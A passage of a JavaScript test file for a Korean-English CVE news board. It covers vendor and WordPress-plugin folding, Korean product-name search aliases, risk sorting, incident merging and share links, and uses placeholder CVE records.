  const items = foldByVendor(rows, 5);
  assert.equal(items.length, 3);
  assert.deepEqual(items[0].incidents.map((i) => i.id), ['CVE-2026-1', 'CVE-2026-2', 'CVE-2026-3', 'CVE-2026-4', 'CVE-2026-5']);
  assert.equal(items[0].vendor, 'ibm');
  assert.equal(items[1], other);
  assert.equal(items[2].id, 'CVE-2026-6'); // another day stays a row
  assert.equal(foldByVendor(rows, 6).length, rows.length); // below the minimum nothing folds
  assert.equal(foldByVendor(rows, 0).length, rows.length); // 0 turns the fold off
});

test('WordPress plugins and themes of a day fold like one vendor, ahead of their own vendor', () => {
  const at = (n) => ({ cves: [`CVE-2026-${n}`], first_seen: '2026-11-08T17:00:00Z', published: `2026-11-08T1${n % 10}:00:00Z`, mentions: [] });
  const wp = [
    { id: 'w1', ...at(1), brief: { text: 'The Turisbook Booking System WordPress plugin through 1.3.8 does not check' } },
    { id: 'w2', ...at(2), brief: { text: 'The JetFormBuilder plugin for WordPress is vulnerable to XSS' } },
    { id: 'w3', ...at(3), brief: { text: 'XSS in Welcart' }, summary: { ko: { title: 'Welcart XSS', summary: '워드프레스 쇼핑몰 플러그인 Welcart의 XSS입니다.' } } },
    { id: 'w4', ...at(4), brief: { text: 'Stored XSS' }, summary: { en: { title: 'WordPress FV Flowplayer plugin stored XSS' } } },
    // an IBM row that is a WordPress plugin joins the WordPress fold, not IBM's
    { id: 'w5', ...at(5), brief: { text: 'An IBM theme for WordPress leaks data' }, products: [{ id: 'ibm:wp_theme', name: 'WP Theme' }] },
  ];
  const ibm = [6, 7, 8, 9].map((n) => ({ id: `i${n}`, ...at(n), brief: { text: 'IBM notice' }, products: [{ id: `ibm:p${n}`, name: `P${n}` }] }));
  const core = { id: 'c', ...at(0), brief: { text: 'Brotli reaches stock WordPress through pingbacks' } }; // not a plugin
  const items = foldByVendor([...wp, core, ...ibm], 5, utcDay);
  assert.equal(items[0].vendor, 'wordpress');
  assert.deepEqual(items[0].incidents.map((i) => i.id), ['w1', 'w2', 'w3', 'w4', 'w5']);
  assert.deepEqual(items.slice(1).map((i) => i.id), ['c', 'i6', 'i7', 'i8', 'i9']); // IBM keeps four: below five, no fold
  const itself = { id: 'x', ...at(0), brief: { text: 'WordPress before 6.4 lets a plugin upload files' }, summary: { products: ['WordPress'] } };
  assert.equal(foldByVendor([itself, ...wp.slice(0, 4)], 5, utcDay).length, 5); // WordPress itself is not a plugin
  assert.deepEqual(['JWT Auth 워드프레스 플러그인', 'Confection WordPress plugin', 'Hello theme for WordPress', 'WPForms'].map(pluginName),
    ['JWT Auth', 'Confection', 'Hello', 'WPForms']); // the fold's line names plugins without repeating "plugin"
});

test('search understands the Korean words people use for systems and devices (윈도우, 공유기)', () => {
  const win = { ...incident('CVE-2026-11', '2026-11-08T00:00:00Z'), products: [{ id: 'microsoft:windows_11', name: 'Microsoft Windows 11' }] };
  const router = { ...incident('CVE-2026-12', '2026-11-08T00:00:00Z'), products: [{ id: 'tp-link:archer_router', name: 'Archer Router' }] };
  const ids = (q) => filterBoard([win, router], [], q, NOW).list.map((i) => i.id);
  assert.deepEqual(ids('윈도우'), [win.id]);
  assert.deepEqual(ids('공유기'), [router.id]);
  assert.deepEqual(ids('리눅스'), []);
});

// 자바 found javascript, 엣지 found "knowledge", 아이폰 found "scenarios" (substrings of free text).
test('a Korean search word matches its English names only in Product names, ids and OS tags, as whole words', () => {
  const at = (id, extra) => ({ ...incident(id, '2026-11-08T00:00:00Z'), ...extra });
  const java = at('CVE-2026-21', { products: [{ id: 'oracle:java_se', name: 'Java SE' }] });
  const js = at('CVE-2026-22', { brief: { text: 'XSS in a JavaScript widget; Java not involved', lead: '' }, products: [{ id: 'acme:javascript_widget', name: 'Javascript Widget' }] });
  const edge = at('CVE-2026-23', { products: [{ id: 'microsoft:edge_chromium', name: 'Edge Chromium' }] });
  const kb = at('CVE-2026-24', { brief: { text: 'Knowledge base plugin leaks posts', lead: '' } });
  const ios = at('CVE-2026-25', { summary: { products: ['Safari'], platforms: ['iOS'], devices: [], ...Object.fromEntries(['ko', 'en'].map((l) => [l, { title: '', summary: '', conditions: [], mitigation: '' }])) } });
  const scenarios = at('CVE-2026-26', { brief: { text: 'Attack scenarios for routers', lead: '' } });
  const korean = at('CVE-2026-27', { brief: { text: '자바 애플릿 문제', lead: '' } });
  const ids = (q) => filterBoard([java, js, edge, kb, ios, scenarios, korean], [], q, NOW).list.map((i) => i.id).sort();
  assert.deepEqual(ids('자바'), [java.id, korean.id]); // the typed word itself still matches free text
  assert.deepEqual(ids('엣지'), [edge.id]);
  assert.deepEqual(ids('아이폰'), [ios.id]);
  assert.deepEqual(ids('공유기'), []); // "routers" in a description is not a Product
});

test('the alias hint names each Korean word used and what it was also searched as', () => {
  assert.deepEqual(aliasesUsed('맥 openssh'), [{ word: '맥', names: ['macOS'] }]);
  assert.deepEqual(aliasesUsed('아이폰'), [{ word: '아이폰', names: ['iOS', 'iPhone'] }]);
  assert.deepEqual(aliasesUsed('openssh'), []);
});

// "oracle" found 8 and 오라클 found 0, as no Product was named Oracle.
test('a Korean alias with no Product of that name finds its English name as a whole word in the text', () => {
  const at = (id, extra) => ({ ...incident(id, '2026-11-08T00:00:00Z'), ...extra });
  const summary = (text) => ({ products: [], platforms: [], devices: [],
    ...Object.fromEntries(['ko', 'en'].map((l) => [l, { title: '', summary: text, conditions: [], mitigation: '' }])) });
  const db = at('CVE-2026-61', { summary: summary('A plugin leaks rows from an Oracle database') });
  const inside = at('CVE-2026-62', { brief: { text: 'OracleDB connector and padding oracles', lead: '' } });
  const product = at('CVE-2026-63', { products: [{ id: 'oracle:weblogic_server', name: 'Oracle WebLogic Server' }] });
  const run = (list) => filterBoard(list, [], '오라클', NOW);
  const fallback = run([db, inside]);
  assert.deepEqual(fallback.list.map((i) => i.id), [db.id]); // "OracleDB" and "oracles" are not the word Oracle
  assert.equal(fallback.inText, true);
  const named = run([db, inside, product]);
  assert.deepEqual(named.list.map((i) => i.id), [product.id]);
  assert.equal(named.inText, false);
  assert.equal(run([inside]).inText, false); // still nothing: the usual no-result state
});

// 43% of rows have no score yet; sorting them last read as "lowest risk".
test('rows with no score yet sort above scored 참고 rows, below 위험, by risk and by CVSS', () => {
  const at = (n, cvss, extra = {}) => ({ ...incident(`CVE-2026-${n}`, `2026-11-0${n}T00:00:00Z`), cvss, ...extra });
  const top = at(1, 9.8);
  const high = at(2, 7.5);
  const low = at(3, 5);
  const none = at(4, undefined);
  const nullScore = at(5, null);
  const exploited = at(6, undefined, { kev: true });
  const ids = (sort) => [low, none, high, top, nullScore, exploited].sort(orderBy(sort)).map((i) => i.id);
  assert.deepEqual(ids('risk'), ['CVE-2026-6', 'CVE-2026-1', 'CVE-2026-2', 'CVE-2026-5', 'CVE-2026-4', 'CVE-2026-3']);
  assert.deepEqual(ids('cvss'), ['CVE-2026-1', 'CVE-2026-2', 'CVE-2026-6', 'CVE-2026-5', 'CVE-2026-4', 'CVE-2026-3']);
});

// IBM's NVD names ("Storage Scale") lost their vendor on badges and in fold lines.
test("a Product name from NVD or the CVE record gets its known vendor in front when it lacks it", () => {
  const tags = (products) => rowTags({ products });
  assert.deepEqual(tags([{ id: 'ibm:storage_scale', name: 'Storage Scale' }]), ['IBM Storage Scale']);
  assert.deepEqual(tags([{ id: 'ibm:qradar', name: 'IBM QRadar' }]), ['IBM QRadar']);
  assert.deepEqual(tags([{ id: 'getgrav:grav', name: 'grav' }]), ['grav']); // an unknown vendor is left alone
  // a Summary's own names are vendor-led already and stay as written
  assert.deepEqual(rowTags({ products: [{ id: 'ibm:qiskit_sdk', name: 'Qiskit Sdk' }], summary: { products: ['Qiskit SDK'], devices: [] } }), ['Qiskit SDK']);
  assert.deepEqual([vendorName('ibm'), vendorName('sonicwall'), vendorName('acme')], ['IBM', 'SonicWall', 'ACME']);
});

// Vendors are added in one file, never in code. The page and the edge hand it to useVendors, and the site keeps no
// copy of its own.
test('vendor spellings are the uploaded vendors.json, handed in by useVendors', () => {
  useVendors({ ...VENDORS, acme_corp: 'Acme Widgets' });
  assert.equal(vendorName('acme_corp'), 'Acme Widgets');
  assert.deepEqual(rowTags({ products: [{ id: 'acme_corp:thing', name: 'Thing' }] }), ['Acme Widgets Thing']);
  assert.equal(productKey('Acme Widgets Thing'), 'thing');
  useVendors(VENDORS); // a file without it: the vendor is unknown again, and nothing of the last file is kept
  assert.equal(knownVendor('acme_corp'), '');
  assert.equal(productKey('Acme Widgets Thing'), 'acme widgets thing');
  useVendors({ __proto__: null, constructor: 'X' }); // keys come from CVE records: no prototype is ever read
  assert.equal(knownVendor('toString'), '');
  useVendors(VENDORS);
});

// The mint line was 0.05 from the dark Clear Green; a Product badge must never read as "all clear".
test('no line colour is a near twin of Clear Green (--ok) in either theme', () => {
  const ok = readFileSync(new URL('../web/board.css', import.meta.url), 'utf8').match(/--ok: light-dark\((#\w{6}), (#\w{6})\)/).slice(1);
  for (const { bg } of LINES) {
    for (const green of ok) {
      const [x, y] = [oklab(bg), oklab(green)];
      const gap = Math.hypot(x[0] - y[0], x[1] - y[1], x[2] - y[2]);
      assert.ok(gap >= 0.13, `${bg} and --ok ${green} are ${gap.toFixed(3)} apart`);
    }
  }
});

// "GemBooking" and "GemBooking WordPress plugin" were two Products (picking one hid the other), SevOne had a Korean
// and an English name, Chengdu Feiyuxing came with and without "(Technology)".
const fullSummary = (products) => ({ products, platforms: [], devices: [],
  ...Object.fromEntries(['ko', 'en'].map((l) => [l, { title: '', summary: '', conditions: [], mitigation: '' }])) });

test('name variants of one Product share its id: generic suffixes, letter case, company words and a known vendor drop out', () => {
  const ids = (name) => productsOf({ summary: { products: [name] } }).map((p) => p.id);
  assert.deepEqual(ids('GemBooking WordPress plugin'), ['name:gembooking']);
  assert.deepEqual(ids('GemBooking'), ['name:gembooking']);
  assert.deepEqual(ids('gembooking plugin'), ['name:gembooking']);
  assert.deepEqual(ids('Starter Theme'), ['name:starter']);
  assert.deepEqual(ids('예약 플러그인'), ['name:예약']);
  assert.deepEqual(ids('IBM SevOne Network Performance Management'), ids('SevOne Network Performance Management'));
  assert.deepEqual(ids('Chengdu Feiyuxing (Technology) VW2100'), ids('Chengdu Feiyuxing VW2100'));
  assert.deepEqual(ids('Theme'), ['name:theme']); // nothing would be left: the name stays
});

test('a picked Product also finds Incidents filed under a variant of its name, and counts them', () => {
  const at = (id, extra) => ({ ...incident(id, '2026-11-07T00:00:00Z'), ...extra });
  const plugin = at('CVE-2026-31', { summary: fullSummary(['GemBooking WordPress plugin']) });
  const nvd = at('CVE-2026-32', { products: [{ id: 'gemcode:gembooking', name: 'Gembooking' }] });
  const paint = at('CVE-2026-33', { summary: fullSummary(['Microsoft Paint']) });
  const iptime = at('CVE-2026-34', { products: [{ id: 'iptime:firmware', name: 'Firmware' }] });
  const tplink = at('CVE-2026-35', { products: [{ id: 'tp-link:firmware', name: 'Firmware' }] });
  const all = [plugin, nvd, paint, iptime, tplink];
  const pick = (...picks) => { const r = filterBoard(all, picks, '', NOW); return [r.list.map((i) => i.id).sort(), r.variants]; };
  assert.deepEqual(pick('name:gembooking'), [[plugin.id, nvd.id], 1]); // the NVD-named one is the variant
  assert.deepEqual(pick('name:gembooking wordpress plugin'), [[plugin.id, nvd.id], 2]); // an old saved pick
  assert.deepEqual(pick('name:microsoft paint'), [[paint.id], 1]);
  assert.deepEqual(pick('iptime:firmware'), [[iptime.id], 0]); // two vendors' "Firmware" are not one Product
  assert.deepEqual(pick('os:windows'), [[], 0]);
});

// OpenSSH with Linux showed 427 Incidents, everything on Linux too.
test('picked Products are either-of, picked operating systems are either-of, and both kinds must hold', () => {
  const at = (id, products, platforms) => ({ ...incident(id, '2026-11-07T00:00:00Z'), products, summary: { products: [], platforms } });
  const sshLinux = at('CVE-2026-41', [openssh], ['Linux']);
  const sshWindows = at('CVE-2026-42', [openssh], ['Windows']);
  const chromeLinux = at('CVE-2026-43', [{ id: 'google:chrome', name: 'Chrome' }], ['Linux']);
  const kernel = at('CVE-2026-44', [], ['Linux']);
  const gem = at('CVE-2026-45', [{ id: 'gemcode:gembooking', name: 'Gembooking' }], ['Linux']);
  const all = [sshLinux, sshWindows, chromeLinux, kernel, gem];
  const pick = (...picks) => { const r = filterBoard(all, picks, '', NOW); return [r.list.map((i) => i.id).sort(), r.variants]; };
  assert.deepEqual(pick(openssh.id), [[sshLinux.id, sshWindows.id], 0]);
  assert.deepEqual(pick('os:windows'), [[sshWindows.id], 0]);
  assert.deepEqual(pick(openssh.id, 'google:chrome'), [[sshLinux.id, sshWindows.id, chromeLinux.id], 0]);
  assert.deepEqual(pick('os:linux', 'os:windows'), [all.map((i) => i.id).sort(), 0]);
  assert.deepEqual(pick(openssh.id, 'os:linux'), [[sshLinux.id], 0]);
  assert.deepEqual(pick('os:linux', openssh.id, 'google:chrome'), [[sshLinux.id, chromeLinux.id], 0]);
  assert.deepEqual(pick('name:gembooking', 'os:linux'), [[gem.id], 1]); // an OS pick never makes a variant exact
});

test('a saved or shared pick of an old variant id reads back as the Product it now belongs to', () => {
  assert.deepEqual(filterFromQuery('p=name%3Agembooking+wordpress+plugin&p=os%3Awindows').picks, ['name:gembooking', 'os:windows']);
});

test('the picker lists an old variant id from products.json once, under the Product it now belongs to', () => {
  const seen = [{ id: 'name:gembooking wordpress plugin', ko: 'GemBooking', en: 'GemBooking' }];
  const i = { ...incident('CVE-2026-36', '2026-11-07T00:00:00Z'), summary: { products: ['GemBooking'] } };
  assert.deepEqual(productList([i], new Date('2026-11-07T12:00:00Z'), 'en', seen).map((p) => p.id), ['name:gembooking']);
});

test('Korean names of common vendors and projects find them', () => {
  const at = (id, product) => ({ ...incident(id, '2026-11-08T00:00:00Z'), products: [product] });
  const apache = at('CVE-2026-41', { id: 'apache:http_server', name: 'Http Server' });
  const github = at('CVE-2026-42', { id: 'github:enterprise_server', name: 'Enterprise Server' });
  const node = at('CVE-2026-43', { id: 'nodejs:node.js', name: 'Node.js' });
  const ids = (q) => filterBoard([apache, github, node], [], q, NOW).list.map((i) => i.id);
  assert.deepEqual([ids('아파치'), ids('깃허브'), ids('노드')], [[apache.id], [github.id], [node.id]]);
  for (const word of ['깃랩', '도커', '쿠버네티스', '엔진엑스', '톰캣', '리액트', '스프링', '시스코', '포티넷', '마이크로소프트', '구글', '애플', '워드프레스']) {
    assert.ok(SEARCH_ALIASES[word]?.length, word);
  }
});

// 아웃룩, 엑셀, 줌, 포토샵, 시놀로지 found nothing. Alias names stay whole words, dots and hyphens included.
test('Korean names of well-known products find them as whole words only (깃 is not GitLab, 워드 not WordPress, 닷넷 not ASP.NET)', () => {
  const at = (n, id, name) => ({ ...incident(`CVE-2026-6${n}`, '2026-11-08T00:00:00Z'), products: [{ id, name }] });
  const all = [at(0, 'git-scm:git', 'Git'), at(1, 'gitlab:gitlab', 'GitLab'), at(2, 'github:enterprise_server', 'GitHub Enterprise Server'),
    at(3, 'name:microsoft word', 'Microsoft Word'), at(4, 'wordpress:wordpress', 'WordPress'),
    at(5, 'microsoft:office', 'Office'), at(6, 'libreoffice:libreoffice', 'LibreOffice'),
    at(7, 'name:.net', '.NET'), at(8, 'microsoft:.net_framework', '.NET Framework'), at(9, 'microsoft:asp.net_core', 'ASP.NET Core')];
  const ids = (q) => filterBoard(all, [], q, NOW).list.map((i) => i.id.slice(-2)).sort();
  assert.deepEqual(ids('깃'), ['60']);
  assert.deepEqual(ids('워드'), ['63']);
  assert.deepEqual(ids('오피스'), ['65']);
  assert.deepEqual(ids('리브레오피스'), ['66']);
  assert.deepEqual(ids('닷넷'), ['67', '68']);
  const dl = [at(0, 'd-link:dir-825', 'DIR-825'), at(1, 'tp-link:archer', 'Archer'), at(2, 'paloaltonetworks:pan-os', 'PAN-OS'), at(3, 'acme:span-osx', 'Span-OSX')];
  const found = (q) => filterBoard(dl, [], q, NOW).list.map((i) => i.id.slice(-2)).sort();
  assert.deepEqual([found('디링크'), found('티피링크'), found('팔로알토')], [['60'], ['61'], ['62']]);
  for (const word of ['아웃룩', '엑셀', '줌', '포토샵', '시놀로지', '카톡', '엘지', '포티게이트']) assert.ok(SEARCH_ALIASES[word]?.length, word);
  assert.deepEqual(SEARCH_ALIASES.팔로알토, ['Palo Alto', 'PAN-OS']);
});

// "파폭" found nothing. Nicknames and abbreviations people type, Latin ones too.
test('nicknames and abbreviations find their Products, and a Latin key still matches free text', () => {
  const at = (n, name, text = '') => ({ ...incident(`CVE-2026-7${n}`, '2026-11-08T00:00:00Z'), brief: { text, lead: '' }, products: name ? [{ id: `name:${name.toLowerCase()}`, name }] : [] });
  const all = [at(0, 'Firefox'), at(1, 'Visual Studio Code'), at(2, 'Microsoft SQL Server 2022'), at(3, 'MySQL Server'),
    at(4, 'Internet Explorer'), at(5, '', 'A postgres extension runs code')];
  const ids = (q) => filterBoard(all, [], q, NOW).list.map((i) => i.id.slice(-2)).sort();
  assert.deepEqual([ids('파폭'), ids('vscode'), ids('mssql'), ids('익스플로러'), ids('postgres')], [['70'], ['71'], ['72'], ['74'], ['75']]);
});

// Measured 11-11 on the live week: 워드 found 488 rows (워드프레스, 키워드), 장고 found 냉장고, 일러 컴파일러.
test('an alias key typed is no hit inside a longer Korean word, yet finds its own word with a particle after it', () => {
  const cases = {
    워드: [['워드 문서', '워드를'], ['워드프레스', '키워드', '패스워드']], 애플: [['애플 기기'], ['애플리케이션']],
    델: [['델 노트북', '델(Dell)'], ['모델', '델타']], 디코: [[], ['디코더']], 일러: [['일러스트레이터'], ['컴파일러']],
    장고: [['장고 프레임워크'], ['냉장고']], 텔레: [['텔레그램'], ['텔레메트리']], 맥: [['맥에서', '맥북'], ['문맥', '맥락']],
    깃: [['깃 저장소'], ['깃허브']], 줌: [[], ['줌라']], 러스트: [['러스트 언어'], ['일러스트레이터']], 인텔: [['인텔 프로세서'], ['인텔리제이']],
  };
  for (const [word, [finds, misses]] of Object.entries(cases)) {
    const rows = [...finds, ...misses].map((text) => ({ ...incident(text, '2026-11-08T00:00:00Z'), brief: { text, lead: '' } }));
    assert.deepEqual(filterBoard(rows, [], word, NOW).list.map((i) => i.id).sort(), [...finds].sort(), word);
  }
  // The alias half is untouched: a Product named so is found whatever the text says.
  const at = (id, name, text) => ({ ...incident(id, '2026-11-08T00:00:00Z'), brief: { text, lead: '' }, products: [{ id: `name:${name.toLowerCase()}`, name }] });
  assert.equal(filterBoard([at('w', 'Microsoft Word', '워드프레스 키워드')], [], '워드', NOW).list.length, 1);
  assert.equal(filterBoard([at('g', 'Git', '깃허브 연동')], [], '깃', NOW).list.length, 1);
});

test('자바 and java never find JavaScript, in either language', () => {
  const at = (id, text) => ({ ...incident(id, '2026-11-08T00:00:00Z'), brief: { text, lead: '' } });
  const koJs = at('CVE-2026-51', '로그인 사용자가 자바스크립트를 저장할 수 있습니다');
  const enJs = at('CVE-2026-52', 'Stored JavaScript in a widget');
  const koJava = at('CVE-2026-53', '자바 입력 검사 도구 문제');
  const enJava = at('CVE-2026-54', 'A Java input checker flaw');
  const ids = (q) => filterBoard([koJs, enJs, koJava, enJava], [], q, NOW).list.map((i) => i.id).sort();
  assert.deepEqual(ids('자바'), [koJava.id]);
  assert.deepEqual(ids('java'), [enJava.id]);
  assert.deepEqual(ids('자바스크립트'), [koJs.id]); // asked for by name, it is found
});

test('a vendor fold member names its vendor in the title', () => {
  assert.equal(vendorLedTitle('Langflow OSS file access bypass', 'IBM', 'IBM Langflow OSS'), 'IBM Langflow OSS file access bypass');
  assert.equal(vendorLedTitle('Langflow OSS 파일 접근 우회', 'IBM', 'Langflow OSS'), 'IBM Langflow OSS 파일 접근 우회');
  assert.equal(vendorLedTitle('IBM QRadar flaw', 'IBM', 'IBM QRadar'), 'IBM QRadar flaw');
  assert.equal(vendorLedTitle('Files readable without a login', 'IBM', 'IBM Langflow OSS'), 'IBM Langflow OSS: Files readable without a login');
  assert.equal(vendorLedTitle('Db2 서버 멈춤', 'IBM', 'IBM Db2 for Linux'), 'IBM Db2 서버 멈춤');
});

// The Pipeline's feed and sitemap lists use a Python port of these rules.
test("the Pipeline's risk rule and search-worthy rule match the page's", () => {
  const kase = JSON.parse(readFileSync(new URL('./fixtures/board/risk-case.json', import.meta.url), 'utf8'));
  for (const c of kase.cases) {
    assert.equal(riskLevel(c.incident), c.risk, c.incident.id);
    assert.equal(searchWorthy(c.incident), c.search_worthy, c.incident.id);
  }
});

// The Board draws first from board/rows.json, whose row views lack the details and the search text.
test('a row view of board/rows.json draws, filters, folds and pins as its full Incident does', () => {
  const kase = JSON.parse(readFileSync(new URL('./fixtures/board/rows-case.json', import.meta.url), 'utf8'));
  const now = Date.parse(kase.now);
  const full = kase.cases.map((c) => c.full);
  const rows = kase.cases.map((c) => c.row);
  // WooCommerce add-ons fold with WordPress plugins, WordPress itself does not.
  for (const [brief, first, answer] of kase.wp_texts) assert.equal(isWordPressPlugin({ brief: { text: brief }, summary: { products: [first] } }), answer, brief);
  for (const c of kase.cases) {
    assert.equal(highlightScore(c.full, now), c.highlight_score, c.full.id);
    assert.equal(isWordPressPlugin(c.full), c.wp_plugin, c.full.id);
    for (const rule of [riskLevel, pinReason, publishedAt, isWordPressPlugin, isExploited, onBoard, briefMarker, highlightScore]) {
      assert.deepEqual(rule(c.row, now), rule(c.full, now), `${rule.name} ${c.full.id}`);
    }
    for (const lang of ['ko', 'en']) assert.deepEqual([rowTags(c.row, lang), productsOf(c.row, lang)], [rowTags(c.full, lang), productsOf(c.full, lang)]);
  }
  for (const c of kase.scores) assert.equal(highlightScore(c.incident, now), c.highlight_score, c.incident.id);
  const ids = (list) => list.map((i) => i.id);
  const shape = (out) => out.map((x) => (x.fold ? [x.fold, ids(x.incidents)] : x.id));
  for (const [picks, opts] of [[[], {}], [[], { sort: 'risk' }], [[], { sort: 'cvss' }], [[], { risk: ['highest'] }], [[], { kev: true }],
    [[], { cvssMin: 7 }], [[], { cve: 'no' }], [[], { has: ['advisory'] }], [['os:windows'], {}], [['name:gembooking'], {}]]) {
    const [a, b] = [filterBoard(full, picks, '', now, opts), filterBoard(rows, picks, '', now, opts)];
    assert.deepEqual([ids(b.highlights), ids(b.list), b.variants], [ids(a.highlights), ids(a.list), a.variants], JSON.stringify([picks, opts]));
    assert.deepEqual(shape(foldByVendor(b.list, undefined, utcDay)), shape(foldByVendor(a.list, undefined, utcDay)));
  }
  // CVE-2026-9003's row view has no text that says "theme for WordPress": the Pipeline's answer keeps it in the fold.
  // Opened, the 9.8 member leads, then Score pending, then 참고.
  assert.deepEqual(shape(foldByVendor(filterBoard(rows, [], '', now).list, undefined, utcDay)).find(Array.isArray), ['wordpress 2026-11-08', ['CVE-2026-9001', 'CVE-2026-9003', 'CVE-2026-9002']]);
});

test('a row view replaces a held full Incident only when what its row shows changed; full Incidents replace as before', () => {
  const fullOne = { id: 'CVE-2026-1', cves: ['CVE-2026-1'], published: '2026-11-08T01:00:00Z', cvss: 7.5,
    products: [{ id: 'ibm:db2', name: 'Db2' }], mentions: [{ kind: 'advisory', url: 'https://a', title: 'A' }],
    summary: { at: '2026-11-08T02:00:00Z', ko: { summary: 'whole' } } };
  const row = { id: 'CVE-2026-1', rows: true, cves: ['CVE-2026-1'], published: '2026-11-08T01:00:00Z', cvss: 7.5,
    products: [{ id: 'ibm:db2', name: 'Db2' }], mentions: [{ kind: 'advisory' }], summary: { at: '2026-11-08T02:00:00Z', ko: { summary: '' } } };
  assert.equal(mergeIncidents([fullOne], [row]).incidents[0], fullOne); // unchanged: the details are still right
  for (const changed of [{ ...row, kev: true }, { ...row, summary: { ...row.summary, at: '2026-11-09T00:00:00Z' } },
    { ...row, mentions: [...row.mentions, { kind: 'discussion', points: 120 }] },
    { ...row, mentions: [{ kind: 'advisory', points: 150 }] }, // HN buzz: pinReason and highlightScore read the points
    { ...row, quick_title: { ko: { title: '새 제목' }, en: { title: 'New title' } } },
    { ...row, known: 'Db2' }, { ...row, known_tier: 3 }]) { // a well-known list edit reaches the Highlights at the next refresh
    assert.equal(mergeIncidents([fullOne], [changed]).incidents[0], changed); // A new KEV, Summary or Mention shows
  }
  assert.equal(mergeIncidents([row], [fullOne]).incidents[0], fullOne);
  const fresher = { ...fullOne, cvss: 9.8 };
  assert.equal(mergeIncidents([fullOne], [fresher]).incidents[0], fresher);
  const newer = { ...row, cvss: 9 };
  assert.equal(mergeIncidents([row], [newer]).incidents[0], newer);
  assert.deepEqual(mergeIncidents([fullOne], [{ id: 'CVE-2026-2', rows: true }]).added, ['CVE-2026-2']);
});

// The full week (board/recent.json) is the truth for row views. One it does not hold left the week or was merged into
// another Incident since the page loaded; a reload would not show it either, and nothing could fill it.
test('the full week replaces row views and drops the row views it does not hold; full Incidents beyond it stay', () => {
  const row = (id) => ({ id, rows: true, cves: [id], mentions: [] });
  const whole = (id) => ({ id, cves: [id], mentions: [{ kind: 'advisory', url: 'https://a' }] });
  const older = whole('CVE-2026-9'); // loaded by 이전 사건 불러오기
  const { incidents, added } = mergeIncidents([row('CVE-2026-1'), row('CVE-2026-2'), older], [whole('CVE-2026-1'), whole('CVE-2026-3')], true);
  assert.deepEqual(incidents.map((i) => [i.id, Boolean(i.rows)]), [['CVE-2026-1', false], ['CVE-2026-9', false], ['CVE-2026-3', false]]);
  assert.deepEqual(added, ['CVE-2026-3']);
  // rows.json is not the whole truth: a row view it lacks stays until the full week says otherwise
  assert.deepEqual(mergeIncidents([row('CVE-2026-2')], [row('CVE-2026-1')]).incidents.map((i) => i.id), ['CVE-2026-2', 'CVE-2026-1']);
});

// "Copy this Incident's link": the Incident page in the visitor's language when the Incident has one (a Summary, on
// the Board, first seen within 90 days, as edge/page.mjs decides), else the Board's #i= link.
test("the copy button gives the Incident page in the visitor's language, and the Board link when there is no page", async () => {
  const now = Date.parse('2026-11-10T00:00:00Z');
  const board = 'https://patchticker.com/';
  const cve = { id: 'CVE-2026-123158', cves: ['CVE-2026-123158'], first_seen: '2026-11-06T00:46:00Z', summary: { ko: {}, en: {} } };
  const s = await slug(cve.id);
  assert.equal(shareLink(cve, s, 'ko', board, now), 'https://patchticker.com/i/CVE-2026-123158');
  assert.equal(shareLink(cve, s, 'en', board, now), 'https://patchticker.com/en/i/CVE-2026-123158');
  const story = { id: 'https://news.ycombinator.com/item?id=50378228', cves: [], first_seen: '2026-11-06T00:00:00Z', summary: { incident: true } };
  assert.equal(shareLink(story, await slug(story.id), 'en', board, now), 'https://patchticker.com/en/i/hn-50378228');

  const boardLink = 'https://patchticker.com/#i=CVE-2026-123158';
  assert.equal(shareLink({ ...cve, summary: undefined }, s, 'ko', board, now), boardLink); // no Summary yet
  assert.equal(shareLink({ ...cve, first_seen: '2026-08-11T23:59:00Z' }, s, 'ko', board, now), boardLink); // past 90 days
  assert.equal(shareLink(cve, undefined, 'ko', board, now), boardLink); // the slug is not ready yet
  const notIncident = { ...story, summary: { incident: false } };
  assert.equal(shareLink(notIncident, await slug(story.id), 'ko', board, now), 'https://patchticker.com/#i=https%3A%2F%2Fnews.ycombinator.com%2Fitem%3Fid%3D50378228');
  // 단독으로 보기 is shown exactly when the copy button gives a page
  for (const i of [cve, story, notIncident, { ...cve, summary: undefined }, { ...cve, first_seen: '2026-08-11T23:59:00Z' }]) {
    assert.equal(hasPage(i, now), shareLink(i, await slug(i.id), 'ko', board, now).includes('/i/'), i.id);
  }
});

test('each CVE shows its Summary line, else its own record text, in the Incident order', () => {
  const incident = { cves: ['CVE-2026-1001', 'CVE-2026-1002', 'CVE-2026-1003', 'CVE-2026-1004'],
    cve_texts: { 'CVE-2026-1001': 'record one', 'CVE-2026-1003': 'record three' },
    summary: { ko: { cve_lines: [{ cve: 'CVE-2026-1002', text: '둘' }, { cve: 'CVE-2026-1001', text: '하나' }] } } };
  assert.deepEqual(cveLines(incident, 'ko'), [{ cve: 'CVE-2026-1001', text: '하나' }, { cve: 'CVE-2026-1002', text: '둘' },
    { cve: 'CVE-2026-1003', text: 'record three' }]);
  assert.deepEqual(cveLines(incident, 'en').map((l) => l.text), ['record one', 'record three']);
  assert.deepEqual(cveLines({ cves: ['CVE-2026-1001'], cve_texts: { 'CVE-2026-1001': 'x' } }, 'ko'), []);
});

test('the first Product skips the operating systems, in the language asked', () => {
  const i = { products: [], summary: { products: ['Android', 'Pixel Camera'], platforms: ['Android', 'Windows'], ko: { names: ['안드로이드', '픽셀 카메라'] } } };
  assert.equal(firstProduct(i, 'en'), 'Pixel Camera');
  assert.equal(firstProduct(i, 'ko'), '픽셀 카메라');
  assert.equal(firstProduct({ products: [], summary: { products: [], platforms: ['Linux'] } }, 'en'), undefined);
});

test('a title falls back from the Summary to the quick title, the source line, then the id', () => {
  const i = { id: 'CVE-2026-1', brief: { text: 'brief' }, quick_title: { en: { title: 'quick' } }, summary: { ko: { title: '요약' } } };
  assert.equal(titleOf(i, 'ko'), '요약');
  assert.equal(titleOf(i, 'en'), 'quick');
  assert.equal(titleOf({ ...i, quick_title: null }, 'en'), 'brief');
  assert.equal(titleOf({ id: 'CVE-2026-1' }, 'en'), 'CVE-2026-1');
});

test('Mentions list advisories first and repositories last', () => {
  assert.deepEqual(MENTION_ORDER, ['advisory', 'writeup', 'cve_record', 'discussion', 'curator', 'notice', 'repo']);
});

test('a CVE record address escapes the ID', () => {
  assert.equal(cveUrl('CVE-2026-1234'), 'https://www.cve.org/CVERecord?id=CVE-2026-1234');
  assert.equal(cveUrl('a&b'), 'https://www.cve.org/CVERecord?id=a%26b');
});

test('only fixes with a product line and a version are usable', () => {
  const good = { for: 'Gen7', version: '7.3.4' };
  assert.deepEqual(usableFixes({ fixes: [good, { for: 'Gen8', version: '' }, { for: 1, version: '8' }, null, { version: '9' }] }), [good]);
  assert.deepEqual(usableFixes({}), []);
